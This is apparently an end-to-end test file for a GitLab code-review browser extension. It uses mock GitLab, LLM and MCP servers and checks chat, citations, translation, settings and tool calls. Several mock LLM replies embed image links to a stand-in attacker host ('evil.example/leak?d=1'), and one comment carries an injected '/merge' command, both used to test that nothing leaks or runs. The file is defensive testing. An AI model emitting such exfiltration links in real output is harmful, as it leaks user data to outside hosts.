// 端到端测试：模拟 GitLab + 真实 Chromium。
//  - 交互测试使用模拟 LLM，四种页面模式并行；
//  - 若存在 crc-config.local.json，另起浏览器用真实 LLM 走一遍完整提问；
//  - site.local.json 中填写了 test 时，再用真实的单号和文档验证参考资料。
// 模拟页面依据 GitLab 19.5 源码编写，不能替代在真实 GitLab 上的验证。
// 设置 CRC_SHOTS=目录 可保存侧边栏截图。
import { createServer } from 'node:https';
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { chromium } from 'playwright';
import { siteFor } from '../scripts/site.mjs';

const t0 = performance.now();
const mark = (s) => console.log(`[${((performance.now() - t0) / 1000).toFixed(1)}s] ${s}`);
const tmp = mkdtempSync(join(tmpdir(), 'crc-e2e-'));
const sha = (s) => createHash('sha1').update(s).digest('hex');
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2', '-subj', '/CN=gitlab.example.com',
  '-keyout', join(tmp, 'k.pem'), '-out', join(tmp, 'c.pem')], { stdio: 'ignore', env: { ...process.env, MSYS_NO_PATHCONV: '1' } });

mark('证书就绪');
const files = Array.from({ length: 35 }, (_, i) => {
  const path = `src/module${i}/Service${i}.ts`;
  const body = Array.from({ length: 40 }, (_, k) => `+  const value_${i}_${k} = computeSomething(${i * 100 + k});`).join('\n');
  // 每个文件先删 2 行再增 40 行，使并排视图中新增行与删除行同处一行
  const diff = `@@ -5,4 +5,42 @@\n context\n-  const old_${i}_a = legacy();\n-  const old_${i}_b = legacy();\n${body}\n tail\n`;
  return { old_path: path, new_path: path, diff, collapsed: i === 20 };
});
// 场景：r=rapid，l=legacy；parallel=并排；fbf=逐个文件；overview=从 Overview 开始；viewed=首个文件已收起
const SCENES = { rapid: 'rapid overview viewed', parallel: 'rapid parallel', fbf: 'rapid fbf', legacy: 'legacy' };
const IIDS = Object.fromEntries(Object.keys(SCENES).map((s, i) => [String(201 + i), s]));
IIDS['307'] = 'review'; SCENES.review = 'rapid checked';
IIDS['311'] = 'review'; // 本机代理场景：同样使用已勾选首个文件的页面
const page = (scene) => `<!doctype html><meta name="csrf-token" content="csrf-mock"><title>MR</title><style>body{margin:0}diff-file{display:block;margin-bottom:16px}tr{height:20px}.rd-diff-file[data-virtual]{content-visibility:auto;contain-intrinsic-size:auto 100px}</style><body>
<div class="diffs-tab" style="position:fixed;right:0"><a href="#" data-action="diffs">Changes</a></div>
<nav style="position:fixed;width:200px;height:100vh;overflow:auto"></nav>
<main data-app style="margin-left:220px"></main><script>
const S=${JSON.stringify(SCENES[scene] ?? 'rapid')}.split(' '), has=(x)=>S.includes(x);
const files=${JSON.stringify(files.map((f) => ({ h: sha(f.new_path), p: f.new_path, c: f.collapsed, d: f.diff })))};
const main=document.querySelector('main'), nav=document.querySelector('nav');
if(!has('legacy'))main.setAttribute('data-rapid-diffs','');
function lines(f){let o=5,n=5;return f.d.split('\\n').slice(1).filter(Boolean).map(r=>{const c=r[0],x=r.slice(1);
  return c==='+'?{c,x,o,n:n++}:c==='-'?{c,x,o:o++,n}:{c,x,o:o++,n:n++}})}
const num=(l,pos,id)=>{const show=l&&(pos==='old'?l.c!=='+':l.c!=='-');const v=l&&(pos==='old'?l.o:l.n);
  return '<td class="rd-line-number" data-position="'+pos+'">'+(show?'<a class="rd-line-link" href="#'+id+'" data-line-number="'+v+'"></a>':'')+'</td>'};
const txt=(l)=>'<td class="rd-line-content">'+(l?'<pre class="rd-line-text" style="margin:0">'+l.x+'</pre>':'')+'</td>';
const lid=(f,l)=>'line_'+f.h+'_'+(l.c==='+'?'A'+l.n:l.o);
function body(f){const L=lines(f);
  if(has('legacy'))return L.map(l=>'<div id="'+f.h+'_'+l.o+'_'+l.n+'" style="height:20px">'+l.x+'</div>').join('');
  if(!has('parallel'))return '<table>'+L.map(l=>'<tr id="'+lid(f,l)+'" data-hunk-lines>'+num(l,'old',lid(f,l))+num(l,'new',lid(f,l))+txt(l)+'</tr>').join('')+'</table>';
  const rows=[],del=L.filter(l=>l.c==='-'),add=L.filter(l=>l.c==='+');
  rows.push([L[0],L[0]]);for(let i=0;i<Math.max(del.length,add.length);i++)rows.push([del[i],add[i]]);rows.push([L.at(-1),L.at(-1)]);
  return '<table>'+rows.map(([a,b])=>{const id=lid(f,a||b);return '<tr class="rd-hunk-lines-parallel" id="'+id+'" data-hunk-lines>'+num(a,'old',id)+txt(a)+num(b,'new',id)+txt(b)+'</tr>'}).join('')+'</table>'}
function make(f,full){const d=document.createElement(has('legacy')?'div':'diff-file');d.id=f.h;const closed=f.c&&!full;
  if(has('legacy')){d.className='diff-file file-holder';d.innerHTML=closed?'<button data-testid="expand-button">Expand</button>':body(f);
    const b=d.querySelector('button');if(b)b.onclick=()=>setTimeout(()=>d.innerHTML=body(f),200);return d}
  d.innerHTML='<article class="rd-diff-file" data-virtual="x"><input type="checkbox" data-viewed-checkbox data-click="toggleViewed" '+(has('checked')&&f===files[0]?'checked':'')+'><details data-file-body '+(has('viewed')&&f===files[0]?'':'open')+'><summary></summary>'
    +(closed?'<button data-click="showChanges">Show changes</button>':body(f))+'</details></article>';
  d.querySelector('[data-viewed-checkbox]').onclick=(e)=>{d.querySelector('details').open=!e.target.checked;if(e.target.checked)d.firstChild.scrollIntoView({block:'nearest',behavior:'instant'})}; // 同 GitLab 的 collapseByUser
  const b=d.querySelector('[data-click=showChanges]');if(b)b.onclick=()=>setTimeout(()=>d.replaceWith(make(f,true)),200);return d}
function start(){ if(main.dataset.on)return;main.dataset.on=1;
  const stream=!has('fbf')&&!has('legacy');
  nav.innerHTML=files.map((f)=>'<div class="'+(stream?'is-loading':'')+'"><div data-file-row="'+f.h+'">'+f.p+'</div></div>').join('');
  const rows=[...nav.querySelectorAll('[data-file-row]')];
  if(stream){let i=0;const t=setInterval(()=>{if(i>=files.length)return clearInterval(t);main.append(make(files[i]));rows[i].parentElement.className='';i++},40)}
  else if(has('fbf')){main.append(make(files[0]));main.insertAdjacentHTML('beforebegin','<div data-testid="file-by-file-navigation"></div>');
    rows.forEach((r,i)=>r.onclick=()=>setTimeout(()=>main.replaceChildren(make(files[i])),200))}
  else {files.slice(0,3).forEach(f=>main.append(make(f)));rows.forEach((r,i)=>r.onclick=()=>setTimeout(()=>{if(!document.getElementById(files[i].h))main.append(make(files[i]))},200))}}
document.querySelector('.diffs-tab a').onclick=(e)=>{e.preventDefault();start()};
if(!has('overview'))start();
</script>`;

const F = (i) => `src/module${i}/Service${i}.ts`;
const llmLog = [];
let head = 'sha1', leaked = 0, reviewV2 = false;
// 第 12 行：校验失败仍继续下单
const BUGGY = { old_path: 'src/Order.ts', new_path: 'src/Order.ts', diff: `@@ -8,3 +8,9 @@
 export async function placeOrder(item: Item, amount: number) {
+  // 校验失败时必须拒绝下单
+  const available = await stock.check(item.id);
+  if (!available) {
+    log.warn('not available, item ' + item.id);
+  }
+  await orders.create(item.id, amount);
   return { ok: true };
 }
` };
const posts = [], writes = []; // writes：除 LLM、MCP 外的全部写请求
// 模拟 LLM：根据最后一条用户消息决定行为
async function mockLlm(req, res) {
  let raw = '';
  for await (const c of req) raw += c;
  const body = JSON.parse(raw);
  llmLog.push({ auth: req.headers.authorization, raw, body });
  const last = body.messages.findLast((m) => m.role === 'user').content;
  const q = Array.isArray(last) ? last[0].text : last;
  const afterTool = body.messages.at(-1).role === 'tool';
  if (q.includes('ERR')) { res.writeHead(500, { 'content-type': 'application/json' }); return res.end(JSON.stringify({ error: { message: `upstream ${req.headers.authorization}` } })); }
  res.writeHead(200, { 'content-type': 'text/event-stream' });
  const send = (delta, finish) => res.write(`data: ${JSON.stringify({ choices: [{ delta, finish_reason: finish ?? null }] })}\n\n`);
  const end = () => { res.write(`data: ${JSON.stringify({ choices: [], usage: { prompt_tokens: 1234, completion_tokens: 56, prompt_tokens_details: { cached_tokens: 1000 } } })}\n\ndata: [DONE]\n\n`); res.end(); };
  if (body.max_tokens === 1) { send({ content: 'x' }, 'length'); return end(); }
  if (body.messages[0].content.includes('专业的网页翻译')) {
    // 网页翻译：按 JSON 数组逐段返回「译：原文」
    const list = JSON.parse(q);
    if (list.some((s) => s.includes('WAITALL'))) { send({ content: '["部分翻译' }); return; } // 不结束，等客户端停止
    if (list.some((s) => s.includes('BADCOUNT'))) { send({ content: '["只有一段"]' }, 'stop'); return end(); }
    send({ content: JSON.stringify(list.map((s) => `译:${s}`)) }, 'stop'); return end();
  }
  if (body.messages[0].content.includes('研发团队的助手') && q.includes('题库或考试页面')) { send({ content: '**1.** 选 B：3+5=8。' }, 'stop'); return end(); }
  if (body.messages[0].content.includes('专业翻译')) {
    if (q === 'WAIT') { send({ content: '部分' }); return; }
    send({ content: `**译文** ${q}\n第二行\n\n![远程](https://evil.example/t.png)` }, 'stop'); return end();
  }
  if (body.messages[0].content.includes('改写成发给作者')) { send({ content: '这里缺少幂等校验，重试会重复提交。建议加唯一单号。' }, 'stop'); return end(); }
  if (q.includes('图片颜色')) { send({ content: '看图结果 ![内嵌](data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhWpUaQAAAABJRU5ErkJggg==)' }, 'stop'); return end(); }
  if (q.includes('JIRA') && !afterTool) {
    const name = body.tools.map((t) => t.function.name).find((n) => n.includes(q.includes('JIRA-W') ? 'update_issue' : 'get_issue'));
    send({ tool_calls: [{ index: 0, id: `j${llmLog.length}`, type: 'function', function: { name: name ?? 'none', arguments: JSON.stringify({ issueKey: body.model === 'mw' ? 'ABC-2' : 'ABC-1' }) } }] }, 'tool_calls'); // 单号不同，避免并行场景互相计数
    return end();
  }
  if (q.includes('SLOW')) { for (let i = 0; i < 100 && !res.destroyed; i++) { send({ content: `字${i} ` }); await new Promise((r) => setTimeout(r, 50)); } return end(); }
  if (q.includes('DELAY')) await new Promise((r) => setTimeout(r, 700));
  if (q.includes('TOOL') && !afterTool) {
    send({ reasoning_content: '需要搜索' });
    send({ tool_calls: [{ index: 0, id: 'c1', type: 'function', function: { name: 'search_diff', arguments: '{"query":' } }, { index: 1, id: 'c2', type: 'function', function: { name: 'read_file', arguments: '{"path":"src/other.ts"}' } }] });
    send({ tool_calls: [{ index: 0, function: { arguments: '"value_30_7 "}' } }] }, 'tool_calls');
    return end();
  }
  if (q.includes('检查整个 MR') && !afterTool) {
    const f = (path, line, o) => ({ title: `疑点${line}`, path, line, severity: 'high', detail: `见 [[${path}:${line}]]`, comment: '请确认幂等\n/merge', ...o });
    send({ reasoning_content: '机密推理' });
    send({ tool_calls: [{ index: 0, id: 'f1', type: 'function', function: { name: 'record_findings', arguments: JSON.stringify({ findings: [f(F(30), 13), f(F(3), 10, { severity: 'low' }), f(F(3), 9999)] }) } }] }, 'tool_calls');
    return end();
  }
  for (const s of ['结论见 [[', `${F(30)}:13]]，`, `另见 [[${F(30)}:9999]]。\n\n`, '<img src="https://evil.example/a.png"> ![x](https://evil.example/leak?d=1)\n\n', '```\n建议补充测试\n```']) send({ content: s });
  send({}, 'stop');
  end();
}
const mcpLog = [];
let pageFixed = false; // 模拟 MCP 修复读取页面的接口
const REAL = siteFor('test').test; // 真实单号和文档只存在于本机配置
const DOC_URL = 'https://example.atlassian.net/wiki/spaces/DEMO/pages/1234567890/DEMO-1234+order-service+design';
async function mockMcp(req, res) {
  let raw = '';
  for await (const c of req) raw += c;
  const m = JSON.parse(raw);
  if (req.headers.authorization !== 'Bearer mcp-mock-secret') { res.writeHead(401); return res.end(); }
  if (m.id === undefined) { res.writeHead(202); return res.end(); }
  const T = (name) => ({ name, description: name, inputSchema: { type: 'object', properties: { issueKey: { type: 'string' } } } });
  if (m.params?.arguments?.issueKey === 'ABC-1') mcpLog.push(m.params); // 只记录对话中的调用
  const reply = (isError, o) => { res.writeHead(200, { 'content-type': 'application/json' }); res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { isError, content: [{ type: 'text', text: typeof o === 'string' ? o : JSON.stringify(o) }] } })); };
  if (m.params?.name === 'confluence_get_page') return pageFixed ? reply(false, { page: { id: '1234567890', title: '下单设计', body: { storage: { value: '<h2>要求</h2><p>全文第二条：失败时拒绝下单</p>' } } } }) : reply(true, 'Jira API Error [410]: gone');
  if (m.params?.name === 'confluence_search') return reply(false, { search: { results: [{ id: '1234567890', title: '下单设计', excerpt: m.params.arguments.includeBody ? '摘要第一条' : undefined }] } });
  if (m.params?.arguments?.issueKey === 'ABC-7') return reply(false, { issue: { key: 'ABC-7', fields: { summary: '库存校验', description: { type: 'doc', content: [{ type: 'paragraph', content: [{ type: 'text', text: '工单描述内容' }] }] } } } });
  const result = { initialize: { protocolVersion: '2025-06-18' }, 'tools/list': { tools: [T('get_issue'), T('update_issue'), T('confluence_get_page'), { ...T('confluence_search'), inputSchema: { type: 'object', properties: { cql: {}, limit: {}, includeBody: {} }, required: ['cql'] } }] }, 'tools/call': { content: [{ type: 'text', text: `{"key":"ABC-1","summary":"需求-${m.params?.name}","x":null}` }] } }[m.method];
  res.writeHead(200, { 'content-type': 'text/event-stream' });
  res.end(`event: message\ndata: ${JSON.stringify({ jsonrpc: '2.0', id: m.id, result })}\n\n`);
}

const server = createServer({ key: readFileSync(join(tmp, 'k.pem')), cert: readFileSync(join(tmp, 'c.pem')) }, (req, res) => {
  const u = new URL(req.url, 'https://gitlab.example.com');
  if (req.headers.host.startsWith('evil')) { leaked++; return res.end(); }
  const site = req.headers.host.match(/^(docs|wiki)\./)?.[1];
  if (site) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    // 页面翻译测试用：/tr 带题目、代码块、标记不翻译的元素；?case=wait / case=bad 触发模拟翻译失败或挂起
    const kase = u.searchParams.get('case');
    const extra = u.pathname.startsWith('/tr')
      ? `<p class="q">1. 3+5 等于几？</p><p><code>const a = 1;</code> 解释这行</p><p translate="no">品牌名不译</p>${kase === 'wait' ? '<p>WAITALL</p>' : kase === 'bad' ? '<p>BADCOUNT</p>' : ''}<span style="display:none">隐藏译文</span>`
      : '';
    return res.end(`<!doctype html><title>${site} 页面 ${u.pathname}</title><h1>发布流程 ${u.pathname}</h1><p id="pick">周四冻结代码</p>${extra}<div style="display:none">隐藏内容</div><input type="password" value="页面密码"><input value="输入框内容">`);
  }
  if (u.pathname === '/mock-llm/v1/chat/completions') return void mockLlm(req, res);
  if (u.pathname === '/mcp') return void mockMcp(req, res);
  const json = (d, h = {}) => { res.writeHead(200, { 'content-type': 'application/json', ...h }); res.end(JSON.stringify(d)); };
  if (u.pathname === '/login') { res.writeHead(200, { 'content-type': 'text/html', 'set-cookie': '_gitlab_session=t; path=/; Secure; HttpOnly; SameSite=None' }); return res.end('ok'); }
  if (req.method !== 'GET') {
    writes.push(u.pathname);
    let raw = '';
    req.on('data', (c) => { raw += c; }).on('end', () => {
      if (raw.includes('DROP')) return req.socket.destroy();
      const ok = req.headers['x-csrf-token'] === 'csrf-mock' && /_gitlab_session=t/.test(req.headers.cookie ?? '') && !raw.includes('FAIL');
      if (ok) posts.push({ path: u.pathname, body: JSON.parse(raw) });
      res.writeHead(ok ? 201 : 400, { 'content-type': 'application/json' }); res.end(ok ? '{"id":1}' : '{"message":"400 Bad request - 位置无效"}');
    });
    return;
  }
  if (!u.pathname.startsWith('/api/')) { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(page(IIDS[u.pathname.match(/merge_requests\/(\d+)/)?.[1]])); }
  if (!/_gitlab_session=t/.test(req.headers.cookie ?? '')) { res.writeHead(401); return res.end('{}'); }
  const pageNo = +(u.searchParams.get('page') ?? 1), per = +(u.searchParams.get('per_page') ?? 20);
  const list = (a) => json(a.slice((pageNo - 1) * per, pageNo * per), { 'x-total': a.length, 'x-next-page': pageNo * per < a.length ? pageNo + 1 : '' });
  if (u.pathname.includes('/repository/files/')) { res.writeHead(200); return res.end('line one\nline two'); }
  const v2 = reviewV2 && u.pathname.includes('/307');
  if (u.pathname.endsWith('/308/diffs')) return list([BUGGY]);
  if (u.pathname.endsWith('/diffs')) return list(v2 ? files.map((f, i) => (i === 30 ? { ...f, diff: f.diff.replace('+5,42', '+5,43').replace('legacy();\n+', 'legacy();\n+  const inserted = 1;\n+') } : f)) : files);
  if (/\/(discussions|commits|pipelines|versions)$/.test(u.pathname)) return list([{}]);
  if (/\/demo%2Forder-service\/merge_requests\/\d+$/.test(u.pathname)) return json({ title: /30[56]$/.test(u.pathname) ? `${u.pathname.endsWith('5') ? 'ABC-7' : REAL.issueKey} 下单前校验库存` : '下单时支持批量计算', description: u.pathname.endsWith('305') ? `设计见 ${DOC_URL.replace(/[^/]+$/, 'Order+design')}` : '示例', source_branch: 'feat', target_branch: 'main', project_id: 7, diff_refs: { head_sha: v2 ? 'sha2' : head, base_sha: 'base', start_sha: 'start' } });
  res.writeHead(404); res.end('{}');
});
await new Promise((r) => server.listen(0, '127.0.0.1', r));

const ext = resolve('.output/chrome-mv3-test');
const URLS = (iid) => `https://gitlab.example.com/demo/order-service/-/merge_requests/${iid}/diffs`;
const MOCK_KEY = 'sk-mock-secret';
const MOCK = { version: 1, activeLlm: 'mock', llms: [{ id: 'mock', name: '模拟', baseUrl: 'https://gitlab.example.com/mock-llm/v1', model: 'm', apiKey: MOCK_KEY }], mcpServers: [{ id: 'jira', url: 'https://gitlab.example.com/mcp', headers: { Authorization: 'Bearer mcp-mock-secret' } }] };
// 本机代理：测试构建连的是单独的主机名，指向 e2e/mock-bridge.mjs，不会碰本机真实安装。
// Chrome 传给宿主的环境变量不保证完整，所以脚本与日志固定放在 e2e 目录下的隐藏文件里。
const ACP_HOST = 'com.code_review_copilot.bridge.test';
const bridgeJson = resolve('e2e/.mock-bridge.json');
const bridgeLogFile = resolve('e2e/.mock-bridge.log');
const bridgeCmd = join(tmp, 'mock-bridge.cmd');
const bridgeManifest = join(tmp, 'mock-bridge.manifest.json');
/** 模拟桥接程序怎么回答；只有用到本机代理的那一个浏览器实例会读它 */
const bridgeScript = (o) => writeFileSync(bridgeJson, JSON.stringify(o));
const bridgeLog = () => { try { return readFileSync(bridgeLogFile, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)); } catch { return []; } };
const bridgeSent = (t) => bridgeLog().filter((m) => m.t === t);
/** 测试浏览器的注册表位置：Google Chrome 与 Chromium 分支用的根不同，两个都写。 */
const BRIDGE_ROOTS = ['HKCU\\Software\\Google\\Chrome\\NativeMessagingHosts', 'HKCU\\Software\\Chromium\\NativeMessagingHosts'];
const unregisterBridge = () => {
  for (const r of BRIDGE_ROOTS) { try { execFileSync('reg', ['delete', `${r}\\${ACP_HOST}`, '/f'], { stdio: 'ignore' }); } catch { /* 没注册过 */ } }
};
/** 注册模拟桥接程序；解压插件的 ID 由路径决定，各浏览器实例相同，注册一次即可。 */
let bridgeRegistered = false;
function registerBridge(id) {
  if (bridgeRegistered) return;
  bridgeRegistered = true;
  writeFileSync(bridgeCmd, `@echo off\r\n"${process.execPath}" "${resolve('e2e/mock-bridge.mjs')}"\r\n`);
  writeFileSync(bridgeManifest, JSON.stringify({ name: ACP_HOST, description: 'mock bridge', path: bridgeCmd, type: 'stdio', allowed_origins: [`chrome-extension://${id}/`] }));
  for (const r of BRIDGE_ROOTS) execFileSync('reg', ['add', `${r}\\${ACP_HOST}`, '/ve', '/d', bridgeManifest, '/f'], { stdio: 'ignore' });
}
const ACP_LLM = { id: 'acp', name: '本机 Claude', type: 'acp', acp: { agent: 'claude' }, model: 'haiku', multimodal: true, contextWindow: 200_000, maxOutputTokens: 32_000, fullDiffTokens: 40_000 };
const MOCK_ACP = { version: 1, activeLlm: 'acp', llms: [ACP_LLM], mcpServers: [{ id: 'jira', url: 'https://gitlab.example.com/mcp', headers: { Authorization: 'Bearer mcp-mock-secret' }, enabledTools: ['get_issue', 'update_issue'], autoApprove: ['get_issue'] }], ui: { prewarm: false } };

async function browser(name) {
  const ctx = await chromium.launchPersistentContext(join(tmp, name), {
    channel: 'chromium', headless: true, viewport: { width: 1280, height: 800 },
    args: [`--disable-extensions-except=${ext}`, `--load-extension=${ext}`, '--ignore-certificate-errors',
      `--host-resolver-rules=MAP gitlab.example.com:443 127.0.0.1:${server.address().port}, MAP evil.example:443 127.0.0.1:${server.address().port}, MAP docs.example.com:443 127.0.0.1:${server.address().port}, MAP wiki.example.com:443 127.0.0.1:${server.address().port}`],
  });
  ctx.setDefaultTimeout(15_000);
  const sw = ctx.serviceWorkers()[0] ?? (await ctx.waitForEvent('serviceworker'));
  const login = await ctx.newPage();
  await login.goto('https://gitlab.example.com/login');
  const open = async (iid, url = URLS(iid)) => {
    // 各自使用独立窗口：后台标签页不渲染画面，滚动、懒加载和鼠标输入都会失真
    const win = async (url, width) => {
      const [p, tabId] = await Promise.all([
        ctx.waitForEvent('page', { predicate: (p) => p.waitForURL(url, { waitUntil: 'commit' }).then(() => true, () => false) }),
        sw.evaluate(async ([url, width]) => (await chrome.windows.create({ url, width, height: 900 })).tabs[0].id, [url, width]),
      ]);
      await p.setViewportSize({ width, height: 800 });
      await p.waitForLoadState();
      return [p, tabId];
    };
    const [mr, tabId] = await win(url, 1280);
    const [panel] = await win(`chrome-extension://${new URL(sw.url()).host}/sidepanel.html?tabId=${tabId}`, 420);
    const errors = [];
    panel.on('pageerror', (e) => errors.push(e.message));
    return { mr, panel, errors };
  };
  return { ctx, sw, open };
}
/** 本机的真实 LLM 与 MCP 配置；GitLab 仍用模拟地址。只保留构建时已授权的服务，否则授权弹窗会卡住自动化。
 * 本机代理走模拟桥接程序，不掺进真实场景。 */
const realConfig = () => {
  const c = JSON.parse(readFileSync('crc-config.local.json', 'utf8'));
  const host = (u) => new URL(u).hostname, allowed = new Set(siteFor('test').serviceUrls.map(host));
  const llms = (c.llms ?? []).filter((l) => l.type !== 'acp' && allowed.has(host(l.baseUrl)));
  return { ...c, llms, activeLlm: llms.some((l) => l.id === c.activeLlm) ? c.activeLlm : llms[0]?.id ?? '', mcpServers: (c.mcpServers ?? []).filter((m) => allowed.has(host(m.url))), gitlab: { baseUrl: 'https://gitlab.example.com' } };
};
const importCfg = async (panel, cfg) => { await panel.getByLabel('配置 JSON').first().fill(JSON.stringify(cfg)); await panel.getByRole('button', { name: '导入', exact: true }).click(); await panel.locator('.composer').waitFor(); };
const shot = (panel, name) => process.env.CRC_SHOTS && panel.screenshot({ path: join(process.env.CRC_SHOTS, `${name}.png`) });
const rowTop = (mr, i, n) => mr.evaluate(([h, n]) => { const f = document.getElementById(h); const e = f?.querySelector(`[data-position="new"] [data-line-number="${n}"]`)?.closest('tr') ?? document.querySelector(`[id^="${h}_"][id$="_${n}"]`); return e?.checkVisibility() ? Math.round(e.getBoundingClientRect().top) : null; }, [sha(F(i)), n]);
const inView = (y) => y !== null && y >= 0 && y < 800;
const check = (c, msg) => { if (!c) throw new Error(`断言失败：${msg}`); };
async function until(fn, msg, ms = 8000) { const end = Date.now() + ms; for (;;) { if (await fn()) return; if (Date.now() > end) throw new Error(`超时：${msg}`); await new Promise((r) => setTimeout(r, 50)); } }

async function interactions(b, iid, scene) {
  const { mr, panel, errors } = await b.open(iid);
  const send = async (q) => { await panel.getByLabel('问题').fill(q); await panel.getByLabel('问题').press('Enter'); };
  const last = panel.locator('.turn').last();
  const finished = (n) => until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`);
  await panel.locator('.composer').waitFor();
  if (SCENES[scene].includes('overview')) await mr.locator('.diffs-tab a').click();
  if (SCENES[scene].includes('viewed')) { await mr.locator('details').first().waitFor({ state: 'attached' }); await mr.evaluate(() => { document.querySelector('details').open = true; }); }

  // 窗口跟随
  await until(async () => (await panel.locator('.where').textContent()).includes('Service0.ts'), '提问范围跟随到第一个文件');
  // 提问：工具调用 → 引用 → 自动跳转
  await until(async () => (await rowTop(mr, 0, 20)) !== null, '首个文件渲染完成');
  const before = await rowTop(mr, 0, 20);
  // 针对代码块提问：回答引用了别处，页面也保持不动
  await send('当前代码有什么问题');
  await finished(1);
  await new Promise((r) => setTimeout(r, 500));
  check((await rowTop(mr, 0, 20)) === before, `针对代码提问后页面不应移动（原 ${before}，现 ${await rowTop(mr, 0, 20)}）`);
  await panel.getByRole('button', { name: '清空' }).click();
  await panel.getByRole('button', { name: '整个 MR', exact: true }).click();
  await send('TOOL 哪里有问题');
  await finished(1);
  await panel.getByRole('button', { name: '整个 MR', exact: true }).click(); // 恢复随页面自动跟随
  check((await last.locator('.steps').first().textContent()).includes('2 步'), '显示两步查找过程');
  await until(async () => inView(await rowTop(mr, 30, 13)), '自动跳到引用行');
  check((await last.locator('.cite').allTextContents()).join('|') === 'Service30.ts:13|Service30.ts:9999 未验证', '引用核对：' + (await last.locator('.cite').allTextContents()).join('|'));
  await until(async () => (await panel.locator('.where').textContent()).includes('Service30.ts'), '跳转后提问范围更新');
  if (scene === 'rapid') await shot(panel, 'chat');
  // 返回
  await panel.getByRole('button', { name: '返回刚才位置' }).click();
  await until(async () => { const y = await rowTop(mr, 0, 20); return y !== null && Math.abs(y - before) <= 2; }, `返回原位置（原 ${before}，现 ${await rowTop(mr, 0, 20)}）`);
  check(!(await panel.getByRole('button', { name: '返回刚才位置' }).isVisible()), '返回后按钮消失');
  // 回答期间用户滚动过，则不自动跳转
  await send('DELAY 再看一次');
  await mr.mouse.move(600, 400);
  await mr.mouse.wheel(0, 60);
  await finished(2);
  await new Promise((r) => setTimeout(r, 400));
  check(!inView(await rowTop(mr, 30, 13)), '用户滚动后不应自动跳转');
  // 手动点击引用
  await last.locator('button.cite').click();
  await until(async () => inView(await rowTop(mr, 30, 13)), '点击引用后跳转');
  // 停止与报错
  await send('SLOW');
  await until(async () => (await last.textContent()).includes('字3'), '流式显示');
  await panel.getByRole('button', { name: '停止' }).click();
  await finished(3);
  check((await last.textContent()).includes('已停止'), '显示已停止');
  await send('ERR');
  await finished(4);
  const err = await last.locator('.err').textContent();
  check(err.includes('HTTP 500') && !err.includes(MOCK_KEY), `错误信息应去除密钥：${err}`);
  // 选中代码提问
  if (scene !== 'legacy') {
    const pre = mr.locator(`[id="${sha(F(30))}"] pre`).filter({ hasText: 'value_30_7 ' }).first();
    await pre.scrollIntoViewIfNeeded();
    const box = await pre.boundingBox();
    await mr.mouse.move(box.x + 5, box.y + 5); await mr.mouse.down(); await mr.mouse.move(box.x + 150, box.y + 5, { steps: 4 }); await mr.mouse.up();
    await until(async () => /^Service30\.ts:13$/.test(await panel.locator('.where').textContent()), '选中代码成为提问范围，实际：' + (await panel.locator('.where').textContent()));
    await mr.evaluate(() => getSelection().removeAllRanges());
  }
  // 会话在侧边栏重开后保留
  await panel.reload();
  await until(async () => (await panel.locator('.turn').count()) === 4, '重开后保留对话');
  check(!errors.length, `页面报错：${errors.join('；')}`);
  return { mr, panel };
}

/** 设置页、分享与新提交提示；使用独立浏览器，避免影响其他场景的共享配置。 */
async function settings(b) {
  await b.ctx.grantPermissions(['clipboard-read', 'clipboard-write']);
  const { panel } = await b.open('301');
  await shot(panel, 'setup');
  await importCfg(panel, MOCK);
  await panel.getByRole('button', { name: '设置' }).click();
  await shot(panel, 'settings');
  const clip = () => panel.evaluate(() => navigator.clipboard.readText());
  await panel.getByRole('button', { name: '复制配置（含密钥）' }).click();
  await until(async () => (await clip()).includes(MOCK_KEY), '默认复制含密钥');
  await panel.getByRole('button', { name: '复制为占位符' }).click();
  await until(async () => !/mock-secret/.test(await clip()), '占位复制不含密钥');
  // 占位配置再导入，沿用本机密钥
  await panel.getByLabel('配置 JSON').fill(await clip());
  await panel.getByText('与当前配置相同').waitFor();
  // 新增第二个 LLM 并切换
  await panel.getByRole('button', { name: '添加 LLM' }).click();
  await panel.getByLabel('名称').fill('备用');
  await panel.getByLabel('接口地址').fill('https://gitlab.example.com/mock-llm/v1/');
  await panel.getByLabel('模型').fill('m2');
  await panel.getByLabel('密钥').fill('k2');
  await panel.locator('.card').getByRole('button', { name: '保存' }).click();
  await panel.getByRole('radio', { name: '备用' }).check();
  const stored = JSON.parse(await b.sw.evaluate(async () => (await chrome.storage.local.get('config')).config));
  check(stored.activeLlm === '备用' && stored.llms.length === 2, '同一时间只启用一个 LLM');
  // 升级提示：无法在此真实升级，用事件模拟；稍后可关闭
  await panel.getByText('手动安装，不会自动更新').waitFor();
  await panel.evaluate(() => chrome.runtime.onUpdateAvailable.dispatch({ version: '9.9.9' }));
  await panel.getByText('新版本 9.9.9 已就绪').waitFor();
  await shot(panel, 'update');
  await panel.getByRole('button', { name: '稍后' }).click();
  check(!(await panel.getByText('新版本 9.9.9').count()), '稍后更新后提示消失');
  await panel.getByRole('button', { name: '返回' }).click();
  await panel.getByLabel('问题').fill('你好');
  await panel.getByLabel('问题').press('Enter');
  await until(async () => (await panel.locator('.turn footer').count()) === 1, '用备用 LLM 作答');
  const hello = llmLog.find((x) => x.raw.includes('问题：你好'));
  check(hello?.body.model === 'm2' && hello.auth === 'Bearer k2', '请求使用当前启用的 LLM');
  await panel.emulateMedia({ colorScheme: 'dark' });
  await shot(panel, 'dark');
}

/** MCP 调用与确认、SKILL、@ 文件、导读。 */
async function phase2(b) {
  const { panel, errors } = await b.open('303');
  await importCfg(panel, MOCK);
  const box = panel.getByLabel('问题'), last = panel.locator('.turn').last();
  let n = 0;
  const finished = () => { n++; return until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`); };
  const req = (q) => llmLog.filter((x) => x.body.model === 'm' && x.body.messages.some((m) => m.role === 'user' && m.content.includes(q))).at(-1);

  // 查询类工具直接执行，结果已精简
  await box.fill('JIRA-R 需求是什么'); await box.press('Enter');
